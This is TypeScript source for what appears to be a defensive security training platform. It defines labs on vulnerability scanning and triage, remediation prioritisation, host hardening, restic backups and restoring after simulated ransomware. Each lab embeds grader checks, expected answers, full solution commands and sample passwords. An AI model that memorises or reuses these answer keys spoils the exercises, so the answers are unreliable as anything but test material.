• Credentialed scans log in and read the installed package versions and changelogs → far more accurate, and they find local issues (sudo, polkit) a network scan cannot see.
Validate before you fix or dismiss:  apt changelog openssh-server | grep CVE-2024-6387   dpkg -l openssh-server
CVSS v3.1 base score: 0.1–3.9 Low, 4.0–6.9 Medium, 7.0–8.9 High, 9.0–10 Critical (vector: AV attack vector, AC complexity, PR privileges, UI user interaction, S scope, C/I/A impact).
Remediate (apt install --only-upgrade PKG), then RESCAN to prove the fix and document accepted false positives.`,
  takeaways: ['Validate scanner findings – banner checks miss backports.', 'Prefer credentialed scans.', 'Rescan after remediation; document false positives.'],
  related: ['SEC-016', 'ETH-006', 'ETH-014'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const t: Topology = { devices: [], links: [] };
    sw(t, 'SW1', rng, 'sw', 300, 220);
    const scan = linuxHost(t, 'SCANNER', rng, 'scan', { ip: `${lan}.5`, x: 120, y: 220 });
    scan.sys!.installed.push('vulnscan');
    dirAt(scan.sys!, '/home/student/reports', 0o755, 'student', 'student');
    const web = linuxHost(t, 'WEB01', rng, 'web', { ip: `${lan}.80`, x: 480, y: 100 });
    const ftp = linuxHost(t, 'FTP01', rng, 'ftp', { ip: `${lan}.21`, x: 480, y: 340 });
    link(t, 'scan', 'eth0', 'sw', fa(1));
    link(t, 'web', 'eth0', 'sw', fa(2));
    link(t, 'ftp', 'eth0', 'sw', fa(3));
    addService(web, 'apache2', 80, 'tcp', '/usr/sbin/apache2 -k start', 'apache2', '2.4.49-1ubuntu1');
    pkg(web.sys!, 'openssh-server', '1:8.9p1-3ubuntu0.10', ['CVE-2024-6387']);
    pkg(web.sys!, 'policykit-1', '0.105-33');
    addService(ftp, 'vsftpd', 21, 'tcp', '/usr/sbin/vsftpd', 'vsftpd', '2.3.4-1');
    pkg(ftp.sys!, 'openssh-server', '1:8.9p1-3ubuntu0.1');
    fileAt(ftp.sys!, '/etc/vsftpd.conf', 'listen=YES\nanonymous_enable=NO\nlocal_enable=YES\n', 0o644);
    if (hard(mode)) pkg(ftp.sys!, 'sudo', '1.9.9-1ubuntu2');
    for (const x of [web, ftp]) x.sys!.fs['/etc/ssh/sshd_config'].c = x.sys!.fs['/etc/ssh/sshd_config'].c!.replace('PermitRootLogin yes', 'PermitRootLogin no');
    const targets: [string, Device][] = [['web', web], ['ftp', ftp]];
    const tasks: Task[] = [
      { id: 'initial', text: 'An initial scan report of both servers is saved as ~/reports/initial.csv on SCANNER.', explain: 'vulnscan --csv …', check: ({ topo }) => ((nodeC(topo, 'scan', '/home/student/reports/initial.csv') ?? '').includes('CVE-2021-41773') ? pass('Initial report saved.') : failR('~/reports/initial.csv does not contain the initial findings.')) },
      { id: 'fix', text: 'Every real vulnerability (network-visible and local) on WEB01 and FTP01 is remediated by upgrading the affected packages.', explain: 'apt install --only-upgrade PKG on each server.', check: ({ topo }) => {
          for (const [id] of targets) {
            const dv = byId(topo, id)!;
            const left = VULNDB.filter((v) => reallyVulnerable(dv, v));
            if (left.length) return failR(`${dv.hostname} is still vulnerable to ${left.map((v) => `${v.cve} (${v.pkg})`).join(', ')}.`);
          }
          return pass('All true positives remediated.');
        } },
      { id: 'final', text: 'A verification rescan after remediation is saved as ~/reports/final.csv – only the documented false positive may remain.', explain: 'Rescan after fixing.', check: ({ topo }) => {
          const c = nodeC(topo, 'scan', '/home/student/reports/final.csv');
          if (!c) return failR('~/reports/final.csv does not exist.');
          const ids = c.trim().split('\n').slice(1).map((l) => l.split(',')[3]);
          const bad = ids.filter((x) => x !== 'CVE-2024-6387');
          return bad.length ? failR(`final.csv still lists ${bad.join(', ')} – rescan after fixing.`) : pass('Rescan clean apart from the false positive.');
        } },
      { id: 'q1', text: 'Answer: which CVE reported on WEB01 is a false positive (already fixed by a backport)?', explain: 'apt changelog openssh-server on WEB01.', check: ({ answers }) => answerEq(answers, 'q1', 'CVE-2024-6387', 'CVE', (x) => x.trim().toUpperCase()) },
      { id: 'q2', text: 'Answer: the highest CVSS score in the initial scan.', explain: 'Critical findings.', check: ({ answers }) => answerEq(answers, 'q2', '9.8', 'Score', (x) => String(Number(x.trim()))) },
    ];
    const ips = `${lan}.80 ${lan}.21`;
    const scanCmds = [`vulnscan --credentialed --csv ~/reports/initial.csv ${ips}`];
    const webCmds = ['apt changelog openssh-server', 'sudo apt install --only-upgrade apache2 policykit-1'];
    const ftpCmds = [`sudo apt install --only-upgrade vsftpd openssh-server${hard(mode) ? ' sudo' : ''}`, 'sudo systemctl restart vsftpd'];
    const finalCmds = [`vulnscan --credentialed --csv ~/reports/final.csv ${ips}`];
    return {
      seed,
      brief: `Run the quarterly vulnerability scan from SCANNER against WEB01 (${lan}.80) and FTP01 (${lan}.21) – the scanner may log in (credentialed scan). Save the report, validate the findings (one is known to be a false positive caused by an Ubuntu backport), remediate everything real, and prove it with a rescan.${hard(mode) ? ' Do not forget local (non-network) findings.' : ''}`,
      summary: lan,
      topology: t,
      tasks,
      answers: [{ id: 'q1', label: 'False-positive CVE' }, { id: 'q2', label: 'Highest CVSS' }],
      examMinutes: 30,
      guided: [
        { title: 'Scan', device: 'SCANNER', cmd: scanCmds[0], body: 'Compare with an unauthenticated scan (omit --credentialed) – what differs?' },
        { title: 'Validate', device: 'WEB01', cmd: 'apt changelog openssh-server', body: 'A backported fix keeps the old upstream version string.' },
        { title: 'Remediate', device: 'WEB01', cmd: 'sudo apt install --only-upgrade apache2 policykit-1', body: 'And on FTP01: vsftpd, openssh-server (check apt list --upgradable).' },
        { title: 'Rescan', device: 'SCANNER', cmd: finalCmds[0], body: 'Only the false positive may remain (the banner still says 8.9p1).' },
      ],
      hints: ['Scan → validate → fix → rescan.', 'apt list --upgradable on each server; apt changelog PKG.', 'WEB01: apache2, policykit-1. FTP01: vsftpd, openssh-server' + (hard(mode) ? ', sudo.' : '.'), 'vulnscan --credentialed --csv FILE IPs ; apt install --only-upgrade PKG', `SCANNER: ${scanCmds[0]}\nWEB01: ${webCmds[1]}\nFTP01: ${ftpCmds[0]}\nSCANNER: ${finalCmds[0]}`],
      solution: `SCANNER: ${scanCmds[0]}\nWEB01: ${webCmds.join(' ; ')}\nFTP01: ${ftpCmds.join(' ; ')}\nSCANNER: ${finalCmds[0]}\nFalse positive: CVE-2024-6387 on WEB01; highest CVSS 9.8.`,
      solve(t) {
        t = sh(t, 'scan', scanCmds);
        t = sh(t, 'web', webCmds);
        t = sh(t, 'ftp', ftpCmds);
        t = sh(t, 'scan', finalCmds);
        return { topo: t, answers: { q1: 'CVE-2024-6387', q2: '9.8' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-016
export const SEC016: FunctionalLab = {
  meta: labById('SEC-016')!,
  canonicalSeed: 416016,
  concept: `CVSS measures severity, not risk. Prioritise with more context:
• KEV – CISA's Known Exploited Vulnerabilities catalog: exploited in the wild → highest urgency (federal deadline typically 2–3 weeks).
• EPSS – probability (0–1) that a CVE will be exploited in the next 30 days.
• Asset criticality and exposure (Internet-facing, crown-jewel data, safety systems).
A documented, repeatable policy beats gut feeling. This lab's policy:
  Tier 1: KEV AND Internet-facing      Tier 2: KEV, OR (CVSS ≥ 9.0 AND Internet-facing)      Tier 3: everything else
  Within a tier: higher score first, score = CVSS × criticality (1–3); ties broken by higher EPSS.
awk/sort help:  awk -F, 'NR>1{print $1, $4*$7}' findings.csv | sort -k2 -nr`,
  takeaways: ['Severity ≠ risk: combine exploitation evidence, likelihood and asset value.', 'Use a written policy so decisions are consistent and defensible.', 'Known-exploited + exposed always goes first.'],
  related: ['SEC-015', 'ETH-012', 'SEC-001'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'VM-MGMT', rng, 'm', { ip: '10.95.0.10', kind: 'pc' });
    const pool = [
      ['CVE-2021-41773', 7.5, true], ['CVE-2021-4034', 7.8, true], ['CVE-2024-6387', 8.1, false], ['CVE-2021-44142', 9.9, false], ['CVE-2023-22809', 7.8, false], ['CVE-2022-3602', 7.5, false], ['CVE-2021-42013', 9.8, true], ['CVE-2021-23017', 7.7, false], ['CVE-2011-2523', 9.8, false],
    ] as const;
    const assets = ['web-portal', 'hr-db', 'build-server', 'vpn-gw', 'file-srv', 'kiosk', 'mail-relay', 'dev-vm'];
    const n = hard(mode) ? 8 : 6;
    let rows: { id: string; asset: string; cve: string; cvss: number; epss: number; kev: boolean; crit: number; inet: boolean }[] = [];
    for (let tries = 0; tries < 50; tries++) {
      const picks = rng.shuffle([...pool]).slice(0, n);
      rows = picks.map((p, i) => ({ id: `F-${100 + i}`, asset: assets[i], cve: p[0], cvss: p[1], kev: p[2], epss: Math.round(rng.int(2, 97)) / 100, crit: rng.int(1, 3), inet: rng.int(0, 2) === 0 }));
      const scores = rows.map((r) => `${r.cvss * r.crit}|${r.epss}`);
      if (new Set(scores).size === rows.length && rows.some((r) => r.kev && r.inet)) break;
    }
    const tier = (r: (typeof rows)[number]) => (r.kev && r.inet ? 1 : r.kev || (r.cvss >= 9 && r.inet) ? 2 : 3);
    const order = [...rows].sort((a, b) => tier(a) - tier(b) || b.cvss * b.crit - a.cvss * a.crit || b.epss - a.epss).map((r) => r.id);
    const csv = ['id,asset,cve,cvss,epss,kev,criticality,internet_facing', ...rows.map((r) => `${r.id},${r.asset},${r.cve},${r.cvss},${r.epss},${r.kev ? 'yes' : 'no'},${r.crit},${r.inet ? 'yes' : 'no'}`)].join('\n') + '\n';
    dirAt(d.sys!, '/home/student/vm', 0o755, 'student', 'student');
    fileAt(d.sys!, '/home/student/vm/findings.csv', csv, 0o644, 'student', 'student');
    const t1 = rows.filter((r) => tier(r) === 1).length;
    const tasks: Task[] = [
      { id: 'order', text: 'Write the remediation order to ~/vm/remediation-order.txt – one finding ID per line, highest priority first, following the policy exactly.', explain: 'Tier, then CVSS × criticality, then EPSS.', check: ({ topo }) => {
          const got = (nodeC(topo, 'm', '/home/student/vm/remediation-order.txt') ?? '').split('\n').map((x) => x.trim()).filter(Boolean);
          if (got.length !== order.length) return failR(`The file has ${got.length} IDs; expected ${order.length}.`);
          const i = got.findIndex((x, k) => x !== order[k]);
          return i < 0 ? pass('Order follows the policy.') : failR(`Position ${i + 1} is ${got[i]} – re-check the policy for that rank.`);
        } },
      { id: 'q1', text: 'Answer: how many findings are Tier 1?', explain: 'KEV and Internet-facing.', check: ({ answers }) => answerEq(answers, 'q1', t1, 'Count') },
      { id: 'q2', text: 'Answer: what does EPSS estimate?', explain: 'Probability of exploitation in the next 30 days.', check: ({ answers }) => pickAnswer(answers, 'q2', 'The probability of exploitation in the next 30 days') },
    ];
    return {
      seed,
      brief: `The scan produced ${n} validated findings (~/vm/findings.csv on VM-MGMT). The patch window is limited, so the CISO wants a defensible order. Apply the vulnerability-management policy:\n• Tier 1: KEV = yes AND internet_facing = yes\n• Tier 2: KEV = yes, OR (CVSS ≥ 9.0 AND internet_facing = yes)\n• Tier 3: everything else\n• Within a tier: higher CVSS × criticality first; ties → higher EPSS first.\n(EPSS values here are training values, not live data.)`,
      summary: order[0],
      topology: t,
      tasks,
      answers: [{ id: 'q1', label: 'Tier 1 count' }, { id: 'q2', label: 'EPSS estimates', options: ['The probability of exploitation in the next 30 days', 'The technical severity', 'Whether a patch exists', 'The business impact'] }],
      examMinutes: 20,
      guided: [
        { title: 'Read the findings', device: 'VM-MGMT', cmd: 'cat ~/vm/findings.csv', body: 'kev and internet_facing decide the tier.' },
        { title: 'Score', device: 'VM-MGMT', cmd: "awk -F, 'NR>1{print $1, $6, $8, $4*$7, $5}' ~/vm/findings.csv", body: 'ID, KEV, exposed, score, EPSS.' },
        { title: 'Write the order', device: 'VM-MGMT', cmd: 'nano ~/vm/remediation-order.txt', body: 'One ID per line, highest priority first.' },
      ],
      hints: ['Tier first, score second, EPSS third.', 'awk can print score = $4*$7.', `Tier 1 has ${t1} finding(s).`, 'sort -k… -nr on the score within each tier.', `Order:\n${order.join('\n')}`],
      solution: `Order: ${order.join(', ')}\nTier 1 count: ${t1}`,
      solve(t) {
        t = sh(t, 'm', [`printf '%s\\n' ${order.join(' ')} > ~/vm/remediation-order.txt`]);
        return { topo: t, answers: { q1: String(t1), q2: 'The probability of exploitation in the next 30 days' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-017
const SYSCTL_WANT: Record<string, string> = {
  'net.ipv4.ip_forward': '0',
  'net.ipv4.conf.all.accept_redirects': '0',
  'net.ipv4.conf.all.send_redirects': '0',
  'net.ipv4.conf.all.rp_filter': '1',
  'net.ipv4.conf.all.log_martians': '1',
};
export const SEC017: FunctionalLab = {
  meta: labById('SEC-017')!,
  canonicalSeed: 417017,
  concept: `System hardening applies a benchmark (CIS, DISA STIG, vendor guides) to reduce attack surface:
• Kernel/network parameters (sysctl): a server that is not a router must not forward packets, accept or send ICMP redirects; enable reverse-path filtering and log martian packets.
  sysctl -w key=value (now)   +   /etc/sysctl.d/99-hardening.conf (persistent)   →   sysctl --system
• Remove or disable services the server does not need (printing: cups, mDNS: avahi-daemon, NFS portmapper: rpcbind).
• Auditing: install and enable auditd.
• Permissions on sensitive files (/etc/shadow 640 root:shadow).
Then verify: sysctl key, systemctl is-enabled, ls -l – and record the evidence.`,
  takeaways: ['Every change must be both live and persistent.', 'Disable what the server does not need.', 'Verify against the benchmark after applying it.'],
  related: ['LNX-014', 'SEC-014', 'WIN-014'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'SRV-DB01', rng, 'srv', { ip: '10.96.0.30' });
    const s = d.sys!;
    s.sysctl = { 'net.ipv4.ip_forward': '1' };
    for (const [n, p, proto] of [['cups', 631, 'tcp'], ['avahi-daemon', 5353, 'udp'], ['rpcbind', 111, 'tcp']] as const) addService(d, n, p, proto, `/usr/sbin/${n}`, n);
    s.fs['/etc/shadow'].mode = hard(mode) ? 0o644 : 0o640;
    const keys = Object.keys(SYSCTL_WANT);
    const tasks: Task[] = [
      { id: 'live', text: 'Running kernel parameters: ' + keys.map((k) => `${k}=${SYSCTL_WANT[k]}`).join(', ') + '.', explain: 'sysctl -w or sysctl --system after writing the file.', check: ({ topo }) => {
          const ss = sysIn(topo, 'srv');
          const bad = keys.filter((k) => sysctlGet(ss, k) !== SYSCTL_WANT[k]);
          return bad.length ? failR(`Not applied: ${bad.map((k) => `${k} = ${sysctlGet(ss, k)}`).join(', ')}.`) : pass('Kernel parameters hardened.');
        } },
      { id: 'persist', text: 'The same parameters are persisted in /etc/sysctl.d/99-hardening.conf.', explain: 'One key = value per line.', check: ({ topo }) => {
          const c = nodeC(topo, 'srv', '/etc/sysctl.d/99-hardening.conf') ?? '';
          const vals = Object.fromEntries(c.split('\n').map((l) => l.replace(/#.*/, '').trim().match(/^([\w.]+)\s*=\s*(\S+)$/)).filter(Boolean).map((m) => [m![1], m![2]]));
          const bad = keys.filter((k) => vals[k] !== SYSCTL_WANT[k]);
          return bad.length ? failR(`Missing or wrong in the file: ${bad.join(', ')}.`) : pass('Persistent.');
        } },
      { id: 'svc', text: 'cups, avahi-daemon and rpcbind are stopped and disabled (or removed).', explain: 'systemctl disable --now …', check: ({ topo }) => {
          const ss = sysIn(topo, 'srv');
          const bad = ['cups', 'avahi-daemon', 'rpcbind'].filter((n) => ss.units.some((u) => u.name === n && (u.active === 'active' || u.enabled)));
          return bad.length ? failR(`Still active/enabled: ${bad.join(', ')}.`) : pass('Unneeded services gone.');
        } },
      { id: 'audit', text: 'auditd is installed, running and enabled.', explain: 'apt install auditd', check: ({ topo }) => {
          const u = sysIn(topo, 'srv').units.find((x) => x.name === 'auditd');
          return u?.active === 'active' && u.enabled ? pass('Auditing on.') : failR('auditd is not installed/running.');
        } },
      ...(hard(mode) ? [{ id: 'shadow', text: '/etc/shadow is mode 640.', explain: 'chmod 640', check: ({ topo }: { topo: Topology }) => (modeOf(sysIn(topo, 'srv').fs['/etc/shadow']) === 0o640 ? pass('shadow protected.') : failR('/etc/shadow is not 640.')) }] : []),
      { id: 'q', text: 'Answer: which command loads all files in /etc/sysctl.d?', explain: 'sysctl --system', check: ({ answers }) => answerEq(answers, 'q', 'sysctl --system', 'Command', (x) => x.trim().replace(/^sudo\s+/, '').toLowerCase()) },
    ];
    const conf = keys.map((k) => `${k} = ${SYSCTL_WANT[k]}`).join('\n') + '\n';
    const cmds = [...writeAsRoot('/etc/sysctl.d/99-hardening.conf', `# CIS-style network hardening\n${conf}`), 'sudo sysctl --system', 'sudo systemctl disable --now cups avahi-daemon rpcbind', 'sudo apt install auditd', ...(hard(mode) ? ['sudo chmod 640 /etc/shadow'] : [])];
    return {
      seed,
      brief: `SRV-DB01 is a database server built from a desktop image. Apply the network and service parts of the hardening benchmark: it is not a router (no forwarding, no redirects in or out), it must use strict reverse-path filtering and log martians – persistently. Remove printing, mDNS and the RPC portmapper, and enable system auditing.${hard(mode) ? ' Also check the permissions of the password hash file.' : ''}`,
      summary: hard(mode) ? 'shadow' : 'base',
      topology: t,
      tasks,
      answers: [{ id: 'q', label: 'Command that loads sysctl.d' }],
      examMinutes: 25,
      guided: [
        { title: 'Current values', device: 'SRV-DB01', cmd: 'sysctl net.ipv4.ip_forward net.ipv4.conf.all.accept_redirects', body: 'sysctl -a lists everything.' },
        { title: 'Persist', device: 'SRV-DB01', cmd: 'sudo nano /etc/sysctl.d/99-hardening.conf', body: 'key = value per line, then sudo sysctl --system.' },
        { title: 'Services', device: 'SRV-DB01', cmd: 'sudo systemctl disable --now cups avahi-daemon rpcbind', body: 'ss -tulnp to confirm the ports are gone.' },
        { title: 'Auditing', device: 'SRV-DB01', cmd: 'sudo apt install auditd', body: 'systemctl status auditd.' },
      ],
      hints: ['Live + persistent; disable unneeded; audit.', 'sysctl KEY ; systemctl list-units ; ss -tulnp', 'rp_filter=1 is strict mode.', 'sysctl.d file + sysctl --system ; systemctl disable --now ; apt install auditd', cmds.join('\n')],
      solution: `/etc/sysctl.d/99-hardening.conf:\n${conf}\n${cmds.slice(1).join('\n')}`,
      solve(t) {
        t = sh(t, 'srv', cmds);
        return { topo: t, answers: { q: 'sysctl --system' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-018
function restServer(d: Device, appendOnly: boolean) {
  const exec = `/usr/local/bin/rest-server --path /srv/restic --listen :8000${appendOnly ? ' --append-only' : ''}`;
  const s = d.sys!;
  s.units.push({ name: 'rest-server', description: 'Rest Server (restic backend)', exec, port: 8000, proto: 'tcp', enabled: true, active: 'active' });
  d.services = [...(d.services ?? []), { name: 'rest-server', proto: 'tcp', port: 8000, running: true }];
  fileAt(s, '/usr/local/bin/rest-server', '(binary)\n', 0o755);
  fileAt(s, '/etc/systemd/system/rest-server.service', `[Unit]\nDescription=Rest Server (restic backend)\n\n[Service]\nExecStart=${exec}\nUser=root\n\n[Install]\nWantedBy=multi-user.target\n`, 0o644);
  dirAt(s, '/srv/restic', 0o700);
}
const snapHas = (snaps: ReturnType<typeof repoSnapshots>, paths: string[]) => paths.every((p) => snaps.some((sn) => Object.keys(sn.files).some((f) => f.startsWith(p + '/'))));
export const SEC018: FunctionalLab = {
  meta: labById('SEC-018')!,
  canonicalSeed: 418018,
  concept: `Backups are your last line of defence against ransomware – if attackers cannot delete them.
3-2-1 rule: 3 copies of the data, on 2 different media/systems, 1 off-site (or offline/immutable). Modern variant 3-2-1-1-0: one immutable copy, 0 errors on restore tests.
restic: encrypted, deduplicated backups.
  echo 'long random passphrase' > /root/.restic-pass ; chmod 600 /root/.restic-pass      (never put the password in scripts)
  restic -r /srv/restic --password-file /root/.restic-pass init
  restic -r rest:http://BKP01:8000/app01 --password-file /root/.restic-pass init
  restic -r … backup /var/www /etc/app ; restic -r … snapshots
Immutability: rest-server --append-only lets clients ADD snapshots but not delete or overwrite them – a compromised client cannot destroy its history.
Automate: a root-only script (mode 700) called from cron (e.g. /etc/cron.d/backup: 30 1 * * * root /usr/local/sbin/backup.sh).`,
  takeaways: ['3-2-1: copies on separate systems, one off-host and immutable.', 'Keep backup credentials in a root-only file, not in scripts.', 'Automate – and test restores (SEC-019).'],
  related: ['SEC-019', 'ICS-013', 'SEC-002'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const t: Topology = { devices: [], links: [] };
    const app = linuxHost(t, 'APP01', rng, 'app', { ip: `${lan}.20`, x: 120, y: 200 });
    const bkp = linuxHost(t, 'BKP01', rng, 'bkp', { ip: `${lan}.200`, x: 520, y: 200 });
    sw(t, 'SW1', rng, 'sw', 320, 200);
    link(t, 'app', 'eth0', 'sw', fa(1));
    link(t, 'bkp', 'eth0', 'sw', fa(2));
    const s = app.sys!;
    s.installed.push('restic');
    fileAt(s, '/var/www/html/index.html', '<h1>Orders</h1>\n');
    fileAt(s, '/var/www/html/orders.php', '<?php /* order entry */ ?>\n');
    fileAt(s, '/etc/app/app.conf', 'db_host=127.0.0.1\nqueue=orders\n', 0o640);
    restServer(bkp, false);
    const pw = rng.pick(['correct-horse-battery-staple-91', 'Backup!Rotates-Q4-2026-Kestrel', 'v4ult-Ember-Granite-Lattice-58']);
    if (hard(mode)) fileAt(s, '/usr/local/sbin/backup.sh', `#!/bin/bash\nexport RESTIC_PASSWORD='${pw}'\nrestic -r /srv/restic backup /var/www\n`, 0o755);
    const R = `rest:http://BKP01:8000/app01`;
    const tasks: Task[] = [
      { id: 'pw', text: 'The repository password is stored only in /root/.restic-pass (root-owned, mode 600).', explain: 'Never in scripts or command history.', check: ({ topo }) => {
          const n = sysIn(topo, 'app').fs['/root/.restic-pass'];
          return n && n.uid === 0 && modeOf(n) === 0o600 && (n.c ?? '').trim().length >= 12 ? pass('Password file protected.') : failR('/root/.restic-pass is missing, too short, or not root-only (600).');
        } },
      { id: 'local', text: 'Copy 2 – a local restic repository /srv/restic on APP01 has a snapshot containing /var/www and /etc/app.', explain: 'restic init + backup.', check: ({ topo }) => (snapHas(repoSnapshots(sysIn(topo, 'app'), '/srv/restic'), ['/var/www', '/etc/app']) ? pass('Local snapshot present.') : failR('No local snapshot with /var/www and /etc/app.')) },
      { id: 'remote', text: `Copy 3 – an off-host repository ${R} (on BKP01) has a snapshot containing /var/www and /etc/app.`, explain: 'Same commands with -r rest:…', check: ({ topo }) => (snapHas(repoSnapshots(sysIn(topo, 'bkp'), '/srv/restic/app01'), ['/var/www', '/etc/app']) ? pass('Off-host snapshot present.') : failR('No snapshot with both paths in the BKP01 repository.')) },
      { id: 'immutable', text: 'rest-server on BKP01 runs in append-only mode.', explain: 'Edit the unit, daemon-reload, restart.', check: ({ topo }) => {
          const u = sysIn(topo, 'bkp').units.find((x) => x.name === 'rest-server');
          return u?.active === 'active' && /--append-only/.test(u.exec) ? pass('Backups are append-only.') : failR('rest-server is not running with --append-only.');
        } },
      { id: 'auto', text: 'Nightly automation: /usr/local/sbin/backup.sh (root-owned, mode 700) backs up to BOTH repositories using --password-file (no password inside), and cron runs it daily as root.', explain: '/etc/cron.d/backup or root crontab.', check: ({ topo }) => {
          const ss = sysIn(topo, 'app');
          const n = ss.fs['/usr/local/sbin/backup.sh'];
          if (!n || n.uid !== 0 || modeOf(n) !== 0o700) return failR('backup.sh is missing or not root-only 700.');
          const c = n.c ?? '';
          if (c.includes(pw)) return failR('The script contains the repository password.');
          if (!c.includes('/root/.restic-pass') || !/--password-file|RESTIC_PASSWORD_FILE/.test(c) || /RESTIC_PASSWORD=/.test(c)) return failR('The script does not use the password file (or still sets RESTIC_PASSWORD).');
          if (!c.includes('/srv/restic') || !c.includes('rest:http://BKP01:8000/app01')) return failR('The script does not back up to both repositories.');
          const cronText = [crontabOf(ss, 'root'), ...Object.entries(ss.fs).filter(([k]) => k.startsWith('/etc/cron.d/')).map(([, v]) => v.c ?? '')].join('\n');
          const ok = cronLines(cronText).some((l) => l.includes('/usr/local/sbin/backup.sh') && (validCronLine(l, false) || validCronLine(l, true)));
          return ok ? pass('Backups are automated.') : failR('No cron entry runs /usr/local/sbin/backup.sh.');
        } },
      { id: 'q', text: 'Answer: what does the 3-2-1 rule require?', explain: '3 copies, 2 media, 1 off-site.', check: ({ answers }) => pickAnswer(answers, 'q', '3 copies, on 2 different media, 1 off-site') },
    ];
    const script = `#!/bin/bash\nset -e\nPW=/root/.restic-pass\nrestic -r /srv/restic --password-file $PW backup /var/www /etc/app\nrestic -r ${R} --password-file $PW backup /var/www /etc/app\n`;
    const unit = `[Unit]\nDescription=Rest Server (restic backend)\n\n[Service]\nExecStart=/usr/local/bin/rest-server --path /srv/restic --listen :8000 --append-only\nUser=root\n\n[Install]\nWantedBy=multi-user.target\n`;
    const bCmds = [...writeAsRoot('/etc/systemd/system/rest-server.service', unit), 'sudo systemctl daemon-reload', 'sudo systemctl restart rest-server'];
    const aCmds = [`echo ${q(pw)} | sudo tee /root/.restic-pass > /dev/null`, 'sudo chmod 600 /root/.restic-pass', 'sudo restic -r /srv/restic --password-file /root/.restic-pass init', `sudo restic -r ${R} --password-file /root/.restic-pass init`, ...writeAsRoot('/usr/local/sbin/backup.sh', script, '700'), 'sudo chown root:root /usr/local/sbin/backup.sh', 'sudo /usr/local/sbin/backup.sh', ...writeAsRoot('/etc/cron.d/backup', '30 1 * * * root /usr/local/sbin/backup.sh\n', '644')];
    return {
      seed,
      brief: `APP01 has no usable backups${hard(mode) ? ' (there is a half-finished script with problems)' : ''}. Implement 3-2-1 for its web content (/var/www) and configuration (/etc/app): the live data, a local restic repository /srv/restic, and an off-host repository on BKP01 (${R}). Make the off-host copy immutable (rest-server append-only), keep the repository password "${pw}" out of scripts, and automate a nightly run.`,
      summary: hard(mode) ? 'fix-script' : 'new',
      topology: t,
      tasks,
      answers: [{ id: 'q', label: '3-2-1 means', options: ['3 copies, on 2 different media, 1 off-site', '3 backups a day, 2 admins, 1 vault', '3 months retention, 2 weeks of dailies, 1 yearly', '3 servers, 2 data centres, 1 cloud'] }],
      examMinutes: 30,
      guided: [
        { title: 'Password file', device: 'APP01', cmd: `echo '${pw}' | sudo tee /root/.restic-pass`, body: 'sudo chmod 600 /root/.restic-pass' },
        { title: 'Repositories', device: 'APP01', cmd: 'sudo restic -r /srv/restic --password-file /root/.restic-pass init', body: `Same with -r ${R}.` },
        { title: 'Immutable remote', device: 'BKP01', cmd: 'sudo nano /etc/systemd/system/rest-server.service', body: 'Add --append-only to ExecStart; daemon-reload; restart rest-server.' },
        { title: 'Script + cron', device: 'APP01', cmd: 'sudo nano /usr/local/sbin/backup.sh', body: 'Two restic backup lines with --password-file; chmod 700; /etc/cron.d/backup: 30 1 * * * root /usr/local/sbin/backup.sh. Run it once.' },
      ],
      hints: ['Password file → repos → immutability → script → cron → run once.', 'restic snapshots on each repo; systemctl cat rest-server', 'cron.d lines include the user field (root).', 'restic init/backup with --password-file; rest-server --append-only', `APP01:\n${aCmds.join('\n')}\nBKP01:\n${bCmds.join('\n')}`],
      solution: `BKP01:\n ${bCmds.join('\n ')}\nAPP01:\n ${aCmds.join('\n ')}`,
      solve(t) {
        t = sh(t, 'bkp', bCmds);
        t = sh(t, 'app', aCmds);
        return { topo: t, answers: { q: '3 copies, on 2 different media, 1 off-site' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-019
export const SEC019: FunctionalLab = {
  meta: labById('SEC-019')!,
  canonicalSeed: 419019,
  concept: `A backup you have never restored is a hope, not a control. Restore tests measure:
• RPO – recovery point objective: how much data you can afford to lose. Achieved RPO = time of incident − time of the last GOOD backup.
• RTO – recovery time objective: how long the restore may take.
Ransomware specifics: choose the last snapshot taken BEFORE the infection – backups that ran after encryption contain encrypted files. Compare snapshot times with the incident timeline; inspect contents before restoring:
  restic -r REPO snapshots          restic -r REPO ls SNAPSHOT          restic -r REPO restore SNAPSHOT --target /
Restoring does not delete files that were not in the snapshot (ransom notes, dropped tools) – clean them up, then verify integrity and document the test.`,
  takeaways: ['Restore the last snapshot from BEFORE the compromise.', 'Achieved RPO = incident time − last good backup.', 'Verify the restored data and remove attacker artefacts.'],
  related: ['SEC-018', 'SOC-011', 'ICS-013'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const t: Topology = { devices: [], links: [] };
    const web = linuxHost(t, 'WEB01', rng, 'web', { ip: `${lan}.80`, x: 120, y: 200 });
    const bkp = linuxHost(t, 'BKP01', rng, 'bkp', { ip: `${lan}.200`, x: 520, y: 200 });
    sw(t, 'SW1', rng, 'sw', 320, 200);
    link(t, 'web', 'eth0', 'sw', fa(1));
    link(t, 'bkp', 'eth0', 'sw', fa(2));
    restServer(bkp, true);
    const ws = web.sys!;
    ws.installed.push('restic');
    const pw = 'Granite-Kestrel-Lattice-2026';
    fileAt(ws, '/root/.restic-pass', pw + '\n', 0o600);
    const D = Date.UTC(2026, 10, 2);
    const incident = D + (rng.int(2, 5) * 60 + rng.int(0, 59)) * 60000;
    const backupHour = 1;
    const version = (v: number) => ({ '/var/www/html/index.html': `<h1>Shop – catalogue v${v}</h1>\n`, '/var/www/html/products.json': `{"version":${v},"items":${10 + v * 3}}\n`, '/var/www/html/app.js': `console.log("shop build ${2000 + v}");\n` });
    const enc = (v: Record<string, string>) => Object.fromEntries(Object.keys(v).map((k) => [k, `ENCRYPTED BY LOCKBYTE\n${hex(sha256(k)).slice(0, 48)}\n`]));
    const snaps = [
      { time: D - 2 * DAY + backupHour * 3600000, host: 'web01', paths: ['/var/www'], files: version(1) },
      { time: D - DAY + backupHour * 3600000, host: 'web01', paths: ['/var/www'], files: version(2) },
      { time: D + backupHour * 3600000, host: 'web01', paths: ['/var/www'], files: version(3) },
